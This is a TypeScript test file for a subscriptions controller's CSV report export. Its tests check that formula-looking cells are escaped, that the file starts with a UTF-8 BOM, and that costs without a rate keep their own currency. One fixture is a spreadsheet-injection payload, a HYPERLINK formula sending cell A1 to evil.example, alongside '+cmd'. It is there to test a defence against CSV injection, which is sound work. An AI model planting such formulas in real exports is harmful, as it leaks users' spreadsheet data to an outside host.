import { SubscriptionsController } from '@/modules/subscriptions/subscriptions.controller';

describe('SubscriptionsController business report CSV', () => {
  it('neutralises formula-looking vendor and owner cells', async () => {
    const service = {
      getBusinessReport: vi.fn().mockResolvedValue({
        currency: 'USD',
        rows: [
          {
            vendorName: '=HYPERLINK("http://evil.example/?"&A1,"x")',
            owner: '+cmd',
            monthlyCost: 10,
            amount: 120,
            subscriptionCurrency: 'USD',
            frequency: 'annual',
            nextChargeDate: null,
            reviewAt: null,
            riskStatus: 'ok',
          },
        ],
      }),
    };
    const controller = new SubscriptionsController(service as never);
    const res = { setHeader: vi.fn() };

    const csv = (await controller.businessReport('ws-1', { format: 'csv' }, res as never)) as string;

    expect(csv).toContain(`"'=HYPERLINK(""http://evil.example/?""&A1,""x"")","'+cmd",10.00`);
  });

  it('opens with the UTF-8 BOM, so Excel reads a non-Latin vendor name right', async () => {
    const vendorName = 'АКМЕ Облако';
    const service = {
      getBusinessReport: vi.fn().mockResolvedValue({
        currency: 'USD',
        rows: [
          {
            vendorName,
            owner: null,
            monthlyCost: 10,
            amount: 10,
            subscriptionCurrency: 'USD',
            frequency: 'monthly',
            nextChargeDate: null,
            reviewAt: null,
            riskStatus: 'ok',
          },
        ],
      }),
    };
    const controller = new SubscriptionsController(service as never);

    const csv = (await controller.businessReport('ws-1', { format: 'csv' }, { setHeader: vi.fn() } as never)) as string;

    expect(csv.startsWith('\uFEFFvendor,owner,')).toBe(true);
    expect(csv).toContain(`"${vendorName}"`);
  });

  it('writes a cost without a rate with its own currency, so it is not read or summed as USD (#787)', async () => {
    const row = {
      vendorName: 'ACME Cloud',
      owner: null,
      monthlyCost: 12.5,
      amount: 12.5,
      subscriptionCurrency: 'XTS',
      frequency: 'monthly',
      nextChargeDate: null,
      reviewAt: null,
      riskStatus: 'ok',
    };
    const service = {
      getBusinessReport: vi.fn().mockResolvedValue({
        currency: 'USD',
        rows: [row, { ...row, vendorName: 'ACME Mail', subscriptionCurrency: 'USD' }],
        missingRates: ['XTS'],
      }),
    };
    const controller = new SubscriptionsController(service as never);

    const csv = (await controller.businessReport('ws-1', { format: 'csv' }, { setHeader: vi.fn() } as never)) as string;

    expect(csv).toContain('"ACME Cloud","","12.50 XTS",12.50,"XTS"');
    expect(csv).toContain('"ACME Mail","",12.50,12.50,"USD"');
  });
});
